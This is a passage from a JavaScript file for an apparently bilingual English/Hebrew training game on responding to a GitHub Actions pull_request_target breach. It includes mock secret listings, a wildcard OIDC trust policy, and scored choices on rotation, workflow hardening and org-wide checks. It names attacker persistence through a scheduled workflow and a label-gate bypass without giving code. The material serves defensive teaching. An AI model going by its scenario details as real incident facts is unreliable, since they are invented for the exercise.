                "ה-workflow כבוי. למה בדיוק ה-job הזה הגיע? אתה מציג את ה-secrets וההרשאות של ה-token שהיו זמינים ל-pr-preview.yml."),
        data: `$ gh secret list --repo acme/api
NPM_TOKEN            (automation token, publish rights on @acme/*)
SENTRY_AUTH_TOKEN
SLACK_WEBHOOK_URL
DOCKERHUB_PASSWORD

OIDC trust (role/gha-api-deploy):
  "StringLike": { "token.actions.githubusercontent.com:sub": "repo:acme/api:*" }
role policy: secretsmanager:GetSecretValue on prod/*, s3:*, ecr:*

GITHUB_TOKEN (write-all) audit log 02:29-02:31:
  git.push   refs/tags/v4.2.1            actor=github-actions[bot]
  git.push   refs/heads/chore/deps-bump  actor=github-actions[bot]  (adds .github/workflows/nightly.yml)`,
        choices: [
          c("Treat every reachable secret as stolen: rotate NPM, Sentry, Slack, Docker Hub and prod/* secrets; delete the pushed tag and branch; audit the new workflow", "להתייחס לכל secret שהיה נגיש כגנוב: לסובב NPM, Sentry, Slack, Docker Hub וכל ה-secrets תחת prod/*; למחוק את ה-tag וה-branch שנדחפו; לבדוק את ה-workflow החדש", "s4", 15,
            "Right. Exfiltration grabbed the whole environment, so scope = everything the job could read, not just what you saw used. The pushed branch with nightly.yml is persistence: a scheduled workflow that would steal fresh secrets every night.",
            "נכון. ה-exfiltration תפס את כל הסביבה, אז ה-scope = כל מה שה-job יכול היה לקרוא, לא רק מה שראית בשימוש. ה-branch שנדחף עם nightly.yml הוא persistence: workflow מתוזמן שהיה גונב secrets טריים כל לילה."),
          c("Rotate only NPM_TOKEN and the Stripe key — those are the ones we saw abused", "לסובב רק את NPM_TOKEN ואת המפתח של Stripe — אלה מה שראינו שנוצל", "lose", -20,
            "Two days later Docker Hub shows a backdoored acme/api:latest, and the nightly.yml workflow on the forgotten branch exfiltrates the newly rotated tokens again. Partial rotation after full exfiltration is no rotation.",
            "יומיים אחרי, ב-Docker Hub מופיע acme/api:latest עם backdoor, וה-workflow nightly.yml על ה-branch שנשכח מוציא שוב את ה-tokens שסובבו עכשיו. סיבוב חלקי אחרי exfiltration מלא זה לא סיבוב.")
        ]
      },
      s4: {
        text: t("Secrets rotated, tag and branch deleted, Stripe key rolled, customers who installed 4.2.1 notified with a published advisory. Before re-enabling previews, you must fix the pipeline itself.",
                "ה-secrets סובבו, ה-tag וה-branch נמחקו, המפתח של Stripe הוחלף, והלקוחות שהתקינו את 4.2.1 קיבלו הודעה עם advisory מפורסם. לפני שמחזירים את ה-previews, צריך לתקן את ה-pipeline עצמו."),
        choices: [
          c("Split: build previews on pull_request (no secrets), upload artifact; a separate workflow_run job with a scoped role deploys it. Pin OIDC sub to environment:production, permissions: {} by default, actions pinned by SHA, npm publish only via the release environment with trusted publishing", "לפצל: לבנות previews על pull_request (בלי secrets) ולהעלות artifact; job נפרד על workflow_run עם role מוגבל עושה לו deploy. לנעול את sub ב-OIDC ל-environment:production, permissions: {} כברירת מחדל, actions נעולים לפי SHA, ו-npm publish רק דרך ה-environment של release עם trusted publishing", "s5", 15,
            "This removes the root cause (untrusted code never runs next to secrets) and shrinks the blast radius of the next mistake: no wildcard trust, no write-all token, no long-lived npm token.",
            "זה מסיר את שורש הבעיה (קוד לא אמין אף פעם לא רץ ליד secrets) ומקטין את ה-blast radius של הטעות הבאה: בלי trust עם wildcard, בלי token עם write-all, ובלי token ארוך-טווח של npm."),
          c("Keep pull_request_target but require a 'safe-to-test' label before it runs", "להשאיר pull_request_target אבל לדרוש label של 'safe-to-test' לפני שהוא רץ", "s5", 0,
            "Better than nothing, but a maintainer labels the PR, the attacker pushes a new commit afterwards, and the privileged job builds it. If you keep the label gate, pin the checkout to the exact reviewed SHA — and still move secrets out of that job.",
            "יותר טוב מכלום, אבל maintainer שם label, התוקף דוחף commit חדש אחרי זה, וה-job המורשה בונה אותו. אם משאירים את שער ה-label, נועלים את ה-checkout ל-SHA המדויק שנבדק — ועדיין מוציאים את ה-secrets מה-job הזה.")
        ]
      },
      s5: {
        text: t("Monday's postmortem. The CTO asks how you'll know this never silently happens again across the org's 180 repos.",
                "Postmortem של יום שני. ה-CTO שואל איך תדע שזה לא יקרה שוב בשקט ב-180 ה-repos של הארגון."),
        choices: [
          c("Org-wide controls: zizmor/actionlint as a required check, require SHA-pinned actions and an allow-list, default GITHUB_TOKEN read-only, CODEOWNERS on .github/workflows, alert on any pull_request_target workflow, audit all OIDC trust policies for wildcards", "בקרות ברמת הארגון: zizmor/actionlint כ-check חובה, חובת actions נעולים לפי SHA ו-allow-list, GITHUB_TOKEN ברירת מחדל read-only, CODEOWNERS על .github/workflows, התראה על כל workflow עם pull_request_target, ובדיקה של כל ה-trust policies של OIDC ל-wildcards", "win", 15,
            "Systemic fixes beat heroics: the same class of bug is now caught at PR time in every repo, and a wildcard OIDC trust can no longer turn one mistake into prod access.",
            "תיקונים מערכתיים עדיפים על גבורה: אותה משפחת באגים נתפסת עכשיו בזמן ה-PR בכל repo, ו-trust של OIDC עם wildcard כבר לא יכול להפוך טעות אחת לגישה לפרוד."),
          c("Send an email reminding engineers to be careful with pull_request_target", "לשלוח מייל שמזכיר למהנדסים להיזהר עם pull_request_target", "lose", -10,
            "Three months later a different repo copies the old pr-preview.yml from a gist. Awareness emails don't scale to 180 repos; guardrails do.",
            "שלושה חודשים אחרי, repo אחר מעתיק את pr-preview.yml הישן מ-gist. מיילים של מודעות לא מחזיקים 180 repos; guardrails כן.")
        ]
      },
      win: {
        text: t("Contained within an hour, every reachable secret rotated, persistence removed, customers informed, and the vulnerable pattern is now blocked org-wide by required checks and tight OIDC trust. Well handled.",
                "הפריצה נבלמה תוך שעה, כל secret נגיש סובב, ה-persistence הוסר, הלקוחות עודכנו, והדפוס הפגיע חסום עכשיו בכל הארגון עם checks חובה ו-trust הדוק ב-OIDC. טיפול מצוין."),
        end: "win"
      },
      lose: {
        text: t("The attacker kept a foothold. Partial cleanup or awareness-only fixes left either live stolen credentials or the same vulnerable workflow pattern in place. Lesson: after CI exfiltration, scope = everything the job could reach, and the fix must be a guardrail, not a reminder.",
                "התוקף שמר על אחיזה. ניקוי חלקי או תיקון של מודעות בלבד השאירו credentials גנובים פעילים או את אותו דפוס workflow פגיע. הלקח: אחרי exfiltration מ-CI, ה-scope = כל מה שה-job יכול היה להגיע אליו, והתיקון חייב להיות guardrail, לא תזכורת."),
        end: "lose"
      }
    },
    lessons: ["cicd-github-actions", "staff-supply-chain", "cloud-secrets-management", "rel-incident-management"]
  });
})();
